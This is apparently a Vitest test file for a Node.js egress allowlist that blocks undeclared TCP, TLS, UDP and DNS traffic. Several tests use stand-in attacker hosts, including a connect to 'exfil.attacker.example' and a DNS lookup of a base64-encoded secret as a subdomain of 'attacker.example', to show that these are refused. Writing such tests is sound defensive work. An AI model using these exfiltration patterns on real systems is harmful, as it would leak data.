// @vitest-environment node
/**
 * The egress allowlist below HTTP: raw TCP/TLS sockets, UDP and DNS. Real
 * local servers; a refused target must never receive a byte.
 */
import { afterEach, beforeAll, afterAll, describe, expect, it } from 'vitest';
import dgram from 'node:dgram';
import dns, { lookup as namedLookup } from 'node:dns';
import http from 'node:http';
import net from 'node:net';
import tls from 'node:tls';
import { egressScopeHook } from './egress-hook';
import { connectTarget, datagramTarget } from './egress-sockets';
import { EgressDeniedError, installEgressAllowlist, installRouteEgressScopes } from './runtime-security';

let allowed: net.Server;
let forbidden: net.Server;
let web: http.Server;
let udp: dgram.Socket;
const seen = { allowed: 0, forbidden: 0, udp: [] as string[] };
const port = (s: net.Server | http.Server) => (s.address() as net.AddressInfo).port;

beforeAll(async () => {
  allowed = net.createServer((s) => { seen.allowed++; s.end('hi'); });
  forbidden = net.createServer((s) => { seen.forbidden++; s.end('secret'); });
  web = http.createServer((_q, res) => res.end('ok'));
  udp = dgram.createSocket('udp4');
  udp.on('message', (m) => seen.udp.push(m.toString()));
  await Promise.all([
    new Promise<void>((ok) => allowed.listen(0, '127.0.0.1', () => ok())),
    new Promise<void>((ok) => forbidden.listen(0, '127.0.0.1', () => ok())),
    new Promise<void>((ok) => web.listen(0, '127.0.0.1', () => ok())),
    new Promise<void>((ok) => udp.bind(0, '127.0.0.1', () => ok())),
  ]);
});
afterAll(async () => {
  await Promise.all([allowed, forbidden, web].map((s) => new Promise<void>((ok) => s.close(() => ok()))));
  udp.close();
});

let restore: (() => void) | undefined;
afterEach(() => {
  restore?.();
  restore = undefined;
  seen.allowed = 0;
  seen.forbidden = 0;
  seen.udp.length = 0;
});

/** Resolves with what the socket received, or rejects with its error. */
const outcome = (socket: net.Socket) =>
  new Promise<string>((ok, fail) => {
    let data = '';
    socket.on('data', (d) => { data += d; });
    socket.on('error', fail);
    socket.on('close', () => ok(data));
  });
const tick = () => new Promise((r) => setTimeout(r, 60));

describe('argument parsing', () => {
  it('finds where a connect() call goes, and leaves local IPC alone', () => {
    expect(connectTarget([{ host: 'db.internal', port: 5432 }])).toEqual({ hostname: 'db.internal', port: 5432 });
    expect(connectTarget([{ port: 6379 }])).toEqual({ hostname: 'localhost', port: 6379 });
    expect(connectTarget([5432, 'db.internal', () => undefined])).toEqual({ hostname: 'db.internal', port: 5432 });
    expect(connectTarget([5432])).toEqual({ hostname: 'localhost', port: 5432 });
    expect(connectTarget(['8080', '10.0.0.5'])).toEqual({ hostname: '10.0.0.5', port: '8080' });
    // net.connect() hands the method one pre-normalised array.
    expect(connectTarget([[{ host: 'a.test', port: 1 }, null]])).toEqual({ hostname: 'a.test', port: 1 });
    expect(connectTarget(['/var/run/app.sock'])).toBeNull();
    expect(connectTarget(['\\\\.\\pipe\\app'])).toBeNull();
    expect(connectTarget([{ path: '/var/run/app.sock' }])).toBeNull();
  });

  it('finds where a datagram goes in every send() form', () => {
    const cb = () => undefined;
    expect(datagramTarget([Buffer.from('x'), 53, '9.9.9.9', cb])).toEqual({ hostname: '9.9.9.9', port: 53 });
    expect(datagramTarget([Buffer.from('x'), 0, 1, 53, '9.9.9.9'])).toEqual({ hostname: '9.9.9.9', port: 53 });
    expect(datagramTarget([Buffer.from('x'), 53])).toEqual({ hostname: 'localhost', port: 53 });
    // A connected socket: connect() was already checked.
    expect(datagramTarget([Buffer.from('x'), cb])).toBeNull();
  });
});

describe('TCP and TLS', () => {
  it('lets a declared host:port through and refuses every other, which never sees a connection', async () => {
    restore = installEgressAllowlist({ allow: [`127.0.0.1:${port(allowed)}`] });
    expect(await outcome(net.connect(port(allowed), '127.0.0.1'))).toBe('hi');
    await expect(outcome(net.connect(port(forbidden), '127.0.0.1'))).rejects.toBeInstanceOf(EgressDeniedError);
    await expect(outcome(net.createConnection({ host: '127.0.0.1', port: port(forbidden) }))).rejects.toBeInstanceOf(EgressDeniedError);
    await expect(outcome(new net.Socket().connect(port(forbidden), '127.0.0.1'))).rejects.toBeInstanceOf(EgressDeniedError);
    await expect(outcome(tls.connect({ host: '127.0.0.1', port: port(forbidden) }))).rejects.toBeInstanceOf(EgressDeniedError);
    await tick();
    expect(seen).toMatchObject({ allowed: 1, forbidden: 0 });
  });

  it('refuses a hostname that is not declared, and a bare IP for a declared name', async () => {
    restore = installEgressAllowlist({ allow: ['api.example.com'] });
    const err = await outcome(net.connect(443, 'exfil.attacker.example')).catch((e: Error) => e);
    expect(err).toBeInstanceOf(EgressDeniedError);
    expect((err as EgressDeniedError).host).toBe('exfil.attacker.example');
    await expect(outcome(net.connect(443, '203.0.113.7'))).rejects.toBeInstanceOf(EgressDeniedError);
  });

  it('HTTP through an allowed host still works with the socket guard underneath', async () => {
    restore = installEgressAllowlist({ allow: [`127.0.0.1:${port(web)}`] });
    const body = await new Promise<string>((ok, fail) => {
      http.get(`http://127.0.0.1:${port(web)}/`, (res) => {
        let d = '';
        res.on('data', (c) => { d += c; });
        res.on('end', () => ok(d));
      }).on('error', fail);
    });
    expect(body).toBe('ok');
    // eslint-disable-next-line pledge/no-unsafe-fetch -- a local test server on a port chosen at run time
    expect(await (await fetch(`http://127.0.0.1:${port(web)}/`)).text()).toBe('ok');
  });

  it('narrows to the matched route inside a request, even when the app-wide list is open', async () => {
    restore = installEgressAllowlist({ allow: ['*'] });
    const off = installRouteEgressScopes({
      routes: [{ path: '/pay', file: 'app/pay/route.ts', capabilities: [`net:127.0.0.1:${port(allowed)}`] }],
      rootDir: '/srv/app',
    });
    try {
      const hook = egressScopeHook()!;
      await hook.run(async () => {
        hook.enter('/srv/app/app/pay/route.ts');
        expect(await outcome(net.connect(port(allowed), '127.0.0.1'))).toBe('hi');
        const err = await outcome(net.connect(port(forbidden), '127.0.0.1')).catch((e: Error) => e);
        expect(err).toBeInstanceOf(EgressDeniedError);
        expect((err as Error).message).toContain('route /pay');
      });
      // Outside a request the open list applies.
      expect(await outcome(net.connect(port(forbidden), '127.0.0.1'))).toBe('secret');
    } finally {
      off();
    }
  });

  it('sockets: false limits the allowlist to fetch and http(s) again', async () => {
    restore = installEgressAllowlist({ allow: ['api.example.com'], sockets: false });
    expect(await outcome(net.connect(port(forbidden), '127.0.0.1'))).toBe('secret');
  });

  it('uninstalling puts the original methods back', async () => {
    const before = { connect: net.Socket.prototype.connect, send: dgram.Socket.prototype.send, lookup: dns.lookup, resolve: dns.promises.resolve };
    restore = installEgressAllowlist({ allow: [] });
    expect(net.Socket.prototype.connect).not.toBe(before.connect);
    restore();
    restore = undefined;
    expect(net.Socket.prototype.connect).toBe(before.connect);
    expect(dgram.Socket.prototype.send).toBe(before.send);
    expect(dns.lookup).toBe(before.lookup);
    expect(dns.promises.resolve).toBe(before.resolve);
    expect(await outcome(net.connect(port(forbidden), '127.0.0.1'))).toBe('secret');
  });
});

describe('UDP', () => {
  const send = (socket: dgram.Socket, ...args: unknown[]) =>
    new Promise<Error | null>((ok) => (socket.send as (...a: unknown[]) => void)(...args, (e: Error | null) => ok(e)));

  it('delivers to a declared address and drops the rest before they leave', async () => {
    const udpPort = (udp.address() as net.AddressInfo).port;
    restore = installEgressAllowlist({ allow: [`127.0.0.1:${udpPort}`] });
    const client = dgram.createSocket('udp4');
    try {
      expect(await send(client, Buffer.from('fine'), udpPort, '127.0.0.1')).toBeNull();
      expect(await send(client, Buffer.from('leak'), udpPort + 1, '127.0.0.1')).toBeInstanceOf(EgressDeniedError);
      expect(await send(client, Buffer.from('leak'), 53, '198.51.100.9')).toBeInstanceOf(EgressDeniedError);
      expect(() => client.connect(53, '198.51.100.9')).toThrow(EgressDeniedError);
      await tick();
      expect(seen.udp).toEqual(['fine']);
    } finally {
      client.close();
    }
  });
});

describe('DNS', () => {
  it('refuses to resolve an undeclared name through every API, so data cannot leave in a hostname', async () => {
    restore = installEgressAllowlist({ allow: ['localhost'] });
    const name = 'c2VjcmV0.attacker.example';
    const viaCallback = (fn: (n: string, cb: (e: Error | null) => void) => void) => new Promise<Error | null>((ok) => fn(name, (e) => ok(e)));

    expect(await viaCallback((n, cb) => dns.lookup(n, cb))).toBeInstanceOf(EgressDeniedError);
    // A binding imported before the guard was installed is guarded too.
    expect(await viaCallback((n, cb) => namedLookup(n, cb))).toBeInstanceOf(EgressDeniedError);
    expect(await viaCallback((n, cb) => dns.resolveTxt(n, cb))).toBeInstanceOf(EgressDeniedError);
    expect(await viaCallback((n, cb) => new dns.Resolver().resolve4(n, cb))).toBeInstanceOf(EgressDeniedError);
    await expect(dns.promises.lookup(name)).rejects.toBeInstanceOf(EgressDeniedError);
    await expect(dns.promises.resolveCname(name)).rejects.toBeInstanceOf(EgressDeniedError);
    await expect(new dns.promises.Resolver().resolveTxt(name)).rejects.toBeInstanceOf(EgressDeniedError);
    expect(() => (dns.lookup as unknown as (n: string) => void)(name)).toThrow(EgressDeniedError);

    // A declared name still resolves.
    expect((await dns.promises.lookup('localhost')).address).toMatch(/^(127\.0\.0\.1|::1)$/);
  });
});
